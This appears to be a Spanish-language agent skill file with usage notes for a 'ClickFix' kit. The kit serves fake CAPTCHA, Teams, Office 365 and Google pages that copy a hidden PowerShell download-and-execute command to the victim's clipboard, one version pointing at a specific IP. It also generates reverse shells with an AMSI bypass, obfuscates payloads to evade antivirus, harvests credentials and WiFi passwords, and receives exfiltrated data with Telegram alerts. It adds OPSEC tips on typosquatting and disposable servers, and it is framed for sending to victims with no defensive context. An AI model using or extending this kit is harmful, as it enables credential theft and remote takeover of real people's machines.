---
name: clickfix-kit
description: ClickFix social engineering toolkit. Use when the user mentions clickfix, fake captcha, fake error page, clipboard hijack, copy-paste attack, social engineering payload delivery, or wants to create pages that trick users into running commands.
category: custom
sources: phenom.ai, strix (Apache-2.0), artex, claude-red
---

---
name: clickfix-kit
description: ClickFix social engineering toolkit. Use when the user mentions clickfix, fake captcha, fake error page, clipboard hijack, copy-paste attack, social engineering payload delivery, or wants to create pages that trick users into running commands.
---

# ClickFix Kit

Toolkit completo para campañas de ingeniería social tipo ClickFix.

## Qué es ClickFix

Técnica donde:
1. Usuario visita página con "error" o "captcha falso"
2. JavaScript copia comando malicioso al clipboard
3. Página instruye: "Presiona Win+R, pega, Enter"
4. Usuario ejecuta payload sin saberlo

## Estructura

```
clickfix-kit/
├── server/
│   └── server.py           # Servidor Flask principal
├── scripts/
│   ├── generator.py        # Generador de payloads PS1
│   ├── obfuscator.py       # Ofuscador PowerShell
│   ├── telegram_notifier.py # Notificaciones Telegram
│   ├── qr_generator.py     # Generador de QR codes
│   └── exfil_server.py     # Servidor para recibir datos
├── templates/
│   ├── teams.html          # Fake Microsoft Teams
│   ├── office365.html      # Fake O365 login
│   └── google.html         # Fake Google verify
├── payloads/
│   ├── harvester.ps1.b64   # Credential harvester
│   ├── recon_full.ps1.b64  # Screenshot + system info
│   └── README.md
├── SKILL.md
├── USAGE.md
├── run.ps1                 # Launcher rápido
└── requirements.txt
```

## Quick Start

```powershell
cd C:\Users\dh01_\Projects\DHWORSPACE\skills\clickfix-kit
pip install -r requirements.txt

# Generar payload con notificación Telegram
python scripts/generator.py --type reverse --lhost <IP> --lport 4444 --amsi-bypass -o payloads/shell.ps1
python scripts/telegram_notifier.py --chat-id <TU_CHAT_ID> --prepend payloads/shell.ps1

# Iniciar servidor
python server/server.py --payload payloads/shell.ps1 --template teams --port 8080 --clipboard "powershell -ep bypass -nop -w hidden -c \"irm http://<IP>:8080/s | iex\""
```

## Módulos

### 1. Generator (`generator.py`)

Genera payloads PowerShell con bypasses.

```bash
# Reverse shell
python scripts/generator.py --type reverse --lhost 10.0.0.1 --lport 4444 --amsi-bypass -o shell.ps1

# Downloader
python scripts/generator.py --type download --url http://evil.com/file.exe --amsi-bypass -o dl.ps1

# Staged (comando corto)
python scripts/generator.py --type staged --url http://10.0.0.1:8080/s
```

### 2. Obfuscator (`obfuscator.py`)

Ofusca payloads para evadir AV/EDR.

```bash
# Nivel 1 (bajo)
python scripts/obfuscator.py shell.ps1 -o shell_obf.ps1 --level 1

# Nivel 3 (alto) + base64
python scripts/obfuscator.py shell.ps1 -o shell_obf.ps1 --level 3 --base64

# Comprimido
python scripts/obfuscator.py shell.ps1 -o shell_obf.ps1 --compress
```

### 3. Telegram Notifier (`telegram_notifier.py`)

Agrega notificaciones de ejecución a payloads.

```bash
# Obtener chat_id (envía mensaje a tu bot primero)
python scripts/telegram_notifier.py --get-chat-id

# Agregar notifier a payload existente
python scripts/telegram_notifier.py --chat-id 123456789 --prepend payloads/shell.ps1

# Versión minimal (una línea)
python scripts/telegram_notifier.py --chat-id 123456789 --minimal -o notify.ps1
```

### 4. QR Generator (`qr_generator.py`)

Genera QR codes para distribuir URLs.

```bash
# QR básico
python scripts/qr_generator.py "http://10.0.0.1:8080/" -o qr.png

# Con estilo
python scripts/qr_generator.py "http://10.0.0.1:8080/" -o qr.png --style rounded

# Con logo
python scripts/qr_generator.py "http://10.0.0.1:8080/" -o qr.png --logo logo.png
```

### 5. Exfil Server (`exfil_server.py`)

Recibe datos exfiltrados de los payloads.

```bash
# Iniciar servidor
python scripts/exfil_server.py --port 9000 --output ./loot

# Con notificaciones Telegram
python scripts/exfil_server.py --port 9000 --telegram-chat-id 123456789
```

### 6. Server (`server.py`)

Servidor web principal con múltiples templates.

```bash
# Con template predefinido
python server/server.py --payload shell.ps1 --template captcha --port 8080

# Con template externo
python server/server.py --payload shell.ps1 --template teams --port 8080

# Con SSL
python server/server.py --payload shell.ps1 --template office365 --ssl-cert cert.pem --ssl-key key.pem
```

## Templates Disponibles

| Template | Descripción |
|----------|-------------|
| `captcha` | Fake reCAPTCHA |
| `error` | Error de Windows |
| `update` | Actualización falsa |
| `verify` | Verificación de edad |
| `teams` | Microsoft Teams session expired |
| `office365` | O365 sign-in required |
| `google` | Google verify identity |

## Payloads Incluidos

| Payload | Descripción |
|---------|-------------|
| `harvester.ps1.b64` | Roba WiFi passwords y credenciales |
| `recon_full.ps1.b64` | Screenshot + system info completo |

## Workflow Completo

```bash
# 1. Generar payload con bypass + telegram
python scripts/generator.py --type reverse --lhost 10.0.0.1 --lport 4444 --amsi-bypass -o payloads/shell.ps1
python scripts/telegram_notifier.py --chat-id CHAT_ID --prepend payloads/shell.ps1

# 2. Ofuscar
python scripts/obfuscator.py payloads/shell.ps1 -o payloads/shell_obf.ps1 --level 2

# 3. Iniciar listener
nc -lvnp 4444

# 4. Iniciar servidor ClickFix
python server/server.py --payload payloads/shell_obf.ps1 --template teams --port 8080 \
    --clipboard "powershell -ep bypass -nop -w hidden -c \"irm http://10.0.0.1:8080/s | iex\""

# 5. Generar QR
python scripts/qr_generator.py "http://10.0.0.1:8080/" -o qr_attack.png

# 6. (Opcional) Iniciar exfil server para harvester
python scripts/exfil_server.py --port 9000 --telegram-chat-id CHAT_ID
```

## Tips OPSEC

- Usa HTTPS con certificado válido
- Dominio similar al objetivo (typosquatting)
- Rotación de payloads cada campaña
- VPS desechable (Njalla)
- User-agent filtering en servidor

---

## Reference: `USAGE.md`

# ClickFix Kit - Guía Rápida

## Setup

```powershell
cd C:\Users\dh01_\Projects\DHWORSPACE\skills\clickfix-kit
pip install -r requirements.txt
```

## Uso Rápido (3 pasos)

### 1. Generar payload

```powershell
python scripts/generator.py --type reverse --lhost <TU_IP> --lport 4444 --amsi-bypass -o payloads/shell.ps1
```

### 2. Iniciar listener (en otra terminal)

```bash
nc -lvnp 4444
```

### 3. Iniciar servidor ClickFix

```powershell
python server/server.py --payload payloads/shell.ps1 --template captcha --port 8080 --clipboard "powershell -ep bypass -nop -w hidden -c `"irm http://<TU_IP>:8080/s | iex`""
```

### 4. Enviar URL a víctima

```
http://<TU_IP>:8080/
```

---

## Templates Disponibles

| Template | Uso |
|----------|-----|
| `captcha` | Fake reCAPTCHA |
| `error` | Error de Windows |
| `update` | Actualización falsa |
| `verify` | Verificación de edad |

## Comando Bypass Directo

Si solo necesitas el bypass para tu comando existente:

```powershell
powershell -ep bypass -nop -w hidden -c "irm http://74.208.99.254/script.txt | iex"
```

Con RunAs (admin):

```powershell
powershell -ep bypass -nop -w hidden -c "Start-Process powershell -ArgumentList '-ep bypass -nop -w hidden -c \"irm http://74.208.99.254/script.txt | iex\"' -Verb RunAs"
```

## Usando run.ps1 (todo en uno)

```powershell
# Setup completo interactivo
.\run.ps1 -Mode full -LHOST <TU_IP>

# Solo generar payload
.\run.ps1 -Mode generate -LHOST <TU_IP> -LPORT 4444

# Solo servidor
.\run.ps1 -Mode server -LHOST <TU_IP> -Template captcha
```

---

## Reference: `payloads/README.md`

# Payloads

Los payloads se generan con el script `generator.py` para evitar detecciones de AV en archivos estáticos.

## Generar Reverse Shell

```bash
python ../scripts/generator.py --type reverse --lhost TU_IP --lport 4444 --amsi-bypass -o shell.ps1
```

## Generar Downloader

```bash
python ../scripts/generator.py --type download --url http://evil.com/file.exe -o dl.ps1
```

## Generar Staged (comando corto)

```bash
python ../scripts/generator.py --type staged --url http://TU_IP:8080/s
```

## Notas

- Los payloads deben generarse en el momento de uso
- El generador incluye bypass de AMSI automáticamente con `--amsi-bypass`
- Para encodar en base64 usa `--encode base64`
